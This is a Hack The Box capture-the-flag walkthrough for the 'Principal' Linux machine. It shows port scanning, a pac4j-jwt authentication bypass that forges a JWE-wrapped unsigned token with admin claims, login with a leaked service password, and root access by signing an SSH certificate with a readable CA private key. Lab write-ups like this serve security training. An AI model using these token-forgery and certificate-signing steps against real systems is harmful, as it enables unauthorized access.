---
title: "HTB Principal: Linux Machine Writeup"
date: 2026-03-13 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Medium
tags: [htb, linux, walkthrough, privilege-escalation, cve-2026-29000, pac4j-jwt, jwt-bypass, jwe, rsa-oaep, ssh-ca, ssh-keygen, jetty, spring-boot, java, pac4j, authentication-bypass, ssh, nmap, rustscan]
description: "HTB Principal Linux machine writeup: enumeration, pac4j-jwt CVE-2026-29000 authentication bypass via forged JWE token with ROLE_ADMIN, JWT signing key exposure, SSH CA key compromise, and root access via signed SSH certificate."
image:
  path: /assets/img/posts/htb-principal/cover.png
  alt: HTB Principal cover image
---

> Machine: [Principal](https://app.hackthebox.com/machines/Principal) (HTB Linux)
> Notion: [Principal](https://app.notion.com/p/322ce541ac898099bb67cd2a46a3b984)

## Difficulty: Medium

## Enumeration

### Rustscan

```text
rustscan -a 10.129.3.233 -- -sVC -T4 -A
```

```text
Open 10.129.3.233:22
Open 10.129.3.233:8080
```

### Nmap

```text
PORT     STATE SERVICE    REASON         VERSION
22/tcp   open  ssh        syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b0:a0:ca:46:bc:c2:cd:7e:10:05:05:2a:b8:c9:48:91 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBI/L7q6P/YK0AiDgynK4UBmJ6IyqoO/QPlkGcV6tb5RgFeIHduOPIUKgMKBVUO36anm3aPmZMR4iZoUACUDwi6s=
|   256 e8:a4:9d:bf:c1:b6:2a:37:93:40:d0:78:00:f5:5f:d9 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK1uLjeHDa2qBOikNycBjD8HqITM6Hj1Oj5B6cvndDMB
8080/tcp open  http-proxy syn-ack ttl 63 Jetty
| http-methods:
|_  Supported Methods: GET HEAD OPTIONS
|_http-open-proxy: Proxy might be redirecting requests
| http-title: Principal Internal Platform - Login
|_Requested resource was /login
|_http-server-header: Jetty
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.1 404 Not Found
|     Date: Fri, 13 Mar 2026 16:49:10 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: application/json
|     {"timestamp":"2026-03-13T16:49:10.952+00:00","status":404,"error":"Not Found","path":"/nice%20ports%2C/Tri%6Eity.txt%2ebak"}
|   GetRequest:
|     HTTP/1.1 302 Found
|     Date: Fri, 13 Mar 2026 16:49:05 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Content-Language: en
|     Location: /login
|     Content-Length: 0
|   HTTPOptions:
|     HTTP/1.1 200 OK
|     Date: Fri, 13 Mar 2026 16:49:09 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Allow: GET,HEAD,OPTIONS
|     Accept-Patch:
|     Content-Length: 0
|   RTSPRequest:
|     HTTP/1.1 505 HTTP Version Not Supported
|     Date: Fri, 13 Mar 2026 16:49:10 GMT
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: text/html;charset=iso-8859-1
|     Content-Length: 349
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=ISO-8859-1"/>
|     <title>Error 505 Unknown Version</title>
|     </head>
|     <body>
|     <h2>HTTP ERROR 505 Unknown Version</h2>
|     <table>
|     <tr><th>URI:</th><td>/badMessage</td></tr>
|     <tr><th>STATUS:</th><td>505</td></tr>
|     <tr><th>MESSAGE:</th><td>Unknown Version</td></tr>
|     </table>
|     </body>
|     </html>
|   Socks5:
|     HTTP/1.1 400 Bad Request
|     Date: Fri, 13 Mar 2026 16:49:11 GMT
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: text/html;charset=iso-8859-1
|     Content-Length: 382
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=ISO-8859-1"/>
|     <title>Error 400 Illegal character CNTL=0x5</title>
|     </head>
|     <body>
|     <h2>HTTP ERROR 400 Illegal character CNTL=0x5</td></tr>
|     </table>
|     </body>
|     </html>
|_    </html>
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8080-TCP:V=7.95%I=7%D=3/13%Time=69B44005%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,A4,"HTTP/1\.1\x20302\x20Found\r\nDate:\x20Fri,\x2013\x20Mar\x2
SF:02026\x2016:49:05\x20GMT\r\nServer:\x20Jetty\r\nX-Powered-By:\x20pac4j-
SF:jwt/6\.0\.3\r\nContent-Language:\x20en\r\nLocation:\x20/login\r\nConten
SF:t-Length:\x200\r\n\r\n")%r(HTTPOptions,A2,"HTTP/1\.1\x20200\x20OK\r\nDa
SF:te:\x20Fri,\x2013\x20Mar\x202026\x2016:49:09\x20GMT\r\nServer:\x20Jetty
SF:\r\nX-Powered-By:\x20pac4j-jwt/6\.0\.3\r\nAllow:\x20GET,HEAD,OPTIONS\r\
SF:nAccept-Patch:\x20\r\nContent-Length:\x200\r\n\r\n")%r(RTSPRequest,220,
SF:"HTTP/1\.1\x20505\x20HTTP\x20Version\x20Not\x20Supported\r\nDate:\x20Fr
SF:i,\x2013\x20Mar\x202026\x2016:49:10\x20GMT\r\nCache-Control:\x20must-re
SF:validate,no-cache,no-store\r\nContent-Type:\x20text/html;charset=iso-88
SF:59-1\r\nContent-Length:\x20349\r\n\r\n<html>\n<head>\n<meta\x20http-equ
SF:iv=\"Content-Type\"\x20content=\"text/html;charset=ISO-8859-1\"/>\n<tit
SF:le>Error\x20505\x20Unknown\x20Version</title>\n</head>\n<body>\n<h2>HTT
SF:P\x20ERROR\x20505\x20Unknown\x20Version</title>\n</head>\n<body>\n<h2>HTTP
SF:P\x20ERROR\x20505\x20Unknown\x20Version</h2>\n<table>\n<tr><th>URI:</th>
SF:<td>/badMessage</td></tr><tr><th>STATUS:</th><td>505</td></tr><tr><th>
SF:MESSAGE:</th><td>Unknown\x20Version</td></tr></table>\n\n</body>\n</html>
SF:n")%r(FourOhFourRequest,13B,"HTTP/1\.1\x20404\x20Not\x20Found\r\nDate:\x20Fri,\x2013\x20Mar\x202026\x2016:49:10\x20GMT\r\nServer:\x20Jetty\r\nX-Powered-By:\x20pac4j-jwt/6\.0\.3\r\nCache-Control:\x20must-revalidate,no-cache,no-store\r\nContent-Type:\x20application/json\r\n\r\n{\"timestamp\":\"2026-03-13T16:49:10.952\+00:00\",\"status\":404,\"error\":\"Not Found\",\"path\":\"/nice%20ports%2C/Tri%6Eity.txt%2ebak\"}")%r(Socks5,232,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nDate:\x20Fri,\x2013\x20Mar\x202026\x2016:49:11\x20GMT\r\nCache-Control:\x20must-revalidate,no-cache,no-store\r\nContent-Type:\x20text/html;charset=iso-8859-1\r\nContent-Length:\x20382\r\n\r\n<html>\n<head>\n<meta\x20http-equiv=\"Content-Type\"\x20content=\"text/html;charset=ISO-8859-1\"/>\n<title>Error\x20400 Illegal character CNTL=0x5</title></head>\n<body>\n<h2>HTTP ERROR 400 Illegal character CNTL=0x5</h2>\n<table>
|_    </html>
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=3/13%OT=22%CT=%CU=34233%PV=Y%DS=2%DC=T%G=N%TM=69B44026
OS:%P=x86_64-pc-linux-gnu)SEQ(SP=106%GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)OPS(
OS:O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11
OS:NW7%O6=M552ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(
OS:R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS
OS:%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=
OS:Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR
OS:O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T
OS:=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=
OS:S)

Uptime guess: 15.872 days (since Thu Feb 26 01:23:26 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=262 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   266.52 ms 10.10.14.1
2   267.02 ms 10.129.3.233
```

### Web Application: Port 8080

The web service runs on port 8080 (Jetty) with a **Principal Internal Platform** login page. The `X-Powered-By: pac4j-jwt/6.0.3` header reveals the authentication library.

![Principal login page](/assets/img/posts/htb-principal/principal-01.png)

![Network tab showing the JWKS request](/assets/img/posts/htb-principal/principal-02.png)

![JWKS response exposing the RSA public key](/assets/img/posts/htb-principal/principal-03.png)

![app.js JWT claims schema and API endpoints](/assets/img/posts/htb-principal/principal-04.png)

### CVE-2026-29000: pac4j-jwt Authentication Bypass

The platform uses **pac4j-jwt v6.0.3** for authentication which is vulnerable to **CVE-2026-29000**: an authentication bypass via forged JWE tokens.

**Vulnerability Details:**
- The `/api/auth/jwks` endpoint exposes the RSA public key used for JWE encryption
- The platform uses JWE with `RSA-OAEP-256` / `A128GCM` encryption
- By fetching the public key from `/api/auth/jwks`, we can forge a JWE token with arbitrary claims
- The `alg` in the JWE protected header is `RSA-OAEP-256` / `A128GCM`
- The `iss` (issuer) is `principal-platform`
- We can forge claims with `role: ROLE_ADMIN` and `sub: admin`

References:
- [CISecurity Advisory](https://www.cisecurity.org/advisory/a-vulnerability-in-pac4j-jwt-jwtauthenticator-could-allow-for-authentication-bypass_2026-019)
- [CodeAnt Research](https://www.codeant.ai/security-research/pac4j-jwt-authentication-bypass-public-key)

### Exploitation: Forging JWE Token

The exploit workflow:
1. Fetch the JWKS from `/api/auth/jwks` to get the RSA public key
2. Forge a plain JWT with `alg: none` containing desired claims (`sub: admin`, `role: ROLE_ADMIN`, `iss: principal-platform`)
3. Wrap the plain JWT in a JWE using the fetched public key with `RSA-OAEP-256` / `A128GCM`
4. Use the forged JWE token as Bearer token to access protected endpoints

**Exploit Script (jwt.py):**

```python
#!/usr/bin/env python3
import argparse
import base64
import json
import time
import sys
import os
import requests
import urllib3
# ... (full script available in screenshots)
```

```text
$ python3 jwt.py --target http://10.129.3.233:8080 --dump-token

╔══════════════════════════════════════════════════════╗
║   CVE-2026-29000  pac4j-jwt Auth Bypass              ║
║   Target: Principal Internal Platform v1.2.0         ║
║   JWE: RSA-OAEP-256 / A128GCM  |  Claim: role       ║
╚══════════════════════════════════════════════════════╝
[*] Fetching JWKS from http://10.129.3.233:8080/api/auth/jwks
[+] Got RSA key  kid=enc-key-1  alg=N/A

[*] Forging claims: {"sub": "admin", "role": "ROLE_ADMIN", "iss": "principal-platform", "iat": 1773423577, "exp": 1804959577}
[+] PlainJWT: eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJST0xFX0FETUlOIiwiaXNzIjoicHJpbmNpcGFsLXBsYXRmb3Jt...

[*] Wrapping in JWE (RSA-OAEP-256 / A128GCM)...
[+] Token built (634 chars)

[TOKEN]
eyJhbGciOiJSU0EtT0FFUC0yNTYiLCJlbmMiOiJBMTI4R0NNIn0.kYpx4_01dptYEpztFKziXQgYUQJSpoqGs14US1_ePEx2hQ8ODLYFsARqtAT3i2C1XUUSFrjG_huScFICUd6unYtYs7SGitNc9sjFaQEQGmYYjHos3Vf72ScsIIvluTrMzviL5frUpUKsEmfdZ9-PqJbtyBKWgkvi6S9GYQlWR5Gis1KrIKn0agYr_vLSKg26VoUBarmOjLow60NaX_ZCb-GfD3cRog9BO9jn_ZFC3pNa4nzDEM91Ywx_GepEF4XTSe44XmUsrGkqo4k5uIhwTLCqhnTRlp_kxD-OLc0knoxDkLJW7L6EjeK8J41JD82N95C7yyPrZoVvWF6YdOQJ8w.f4aTGxcjjc-c4p0H.cYlc4gMjGB2A9vBiKa9qfyT80mPd8d6cJLk-M0zJK_azMOZweK-x2FnfLSsk02DQp8JREfab000BpIZWcwNoO_oaaWFBeXouRDrULrgi-b1IjYmFJxko5a-y90qxzjuTs1W2SOzS0xqylscCjJ-b5s6UnuKU3gthNgBhGgUdC7mrH8QSubpJVMdvxnlvFD6j3nbK4HE.qsA9tn6Ye1ep5Y_K0adIHw
```

![jwt.py forging a JWE token and dashboard response](/assets/img/posts/htb-principal/principal-05.png)

With the forged token, we can access admin endpoints:
- `/api/dashboard` - Dashboard access
- `/api/users` - User list (ADMIN only)
- `/api/settings` - Settings (ADMIN only)

### Credentials Discovered

From the admin panel:

```json
{
  "username": "svc-deploy",
  "encryptionKey": "D3pl0y_$$H_Now42!"
}
```

![Settings API response showing the svc-deploy encryptionKey](/assets/img/posts/htb-principal/principal-06.png)

### SSH as svc-deploy

```bash
ssh svc-deploy@10.129.3.233
# Password: D3pl0y_$$H_Now42!
```


## Privilege Escalation: SSH CA Key Compromise

### SSH Configuration Analysis

```bash
svc-deploy@principal:/opt/principal/ssh$ cat /etc/ssh/sshd_config.d/60-principal.conf
# Principal machine SSH configuration
PubkeyAuthentication yes
PasswordAuthentication yes
PermitRootLogin prohibit-password
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```

The SSH daemon trusts a Certificate Authority (`ca.pub`) for user certificates. The private CA key (`ca`) is readable by the `deployers` group which `svc-deploy` belongs to.

```bash
svc-deploy@principal:/opt/principal/ssh$ ls -la
-rw-r----- 1 root deployers  288 Mar  5 21:05 README.txt
-rw-r----- 1 root deployers 3381 Mar  5 21:05 ca
-rw-r--r--  1 root root       742 Mar  5 21:05 ca.pub
```

### SSH Certificate Attack

Since `svc-deploy` is in the `deployers` group, we can read the private CA key (`ca`) and sign our own SSH certificate for `root`.

```bash
# Generate a key pair
ssh-keygen -t rsa -b 4096 -f test

# Sign our public key with the CA private key
ssh-keygen -s ca -I root-cert -n root -V +52w test.pub
# Signed user key test-cert.pub: id "root-cert" serial 0 for root valid from 2026-03-14T20:49:00 to 2027-03-13T20:50:15

# SSH as root using the signed certificate
ssh -i test root@10.129.3.233
```

```text
root@principal:~# cat root.txt
7013dc8e9cf3f3050793e8dfd2e7a948
```

PWNED!
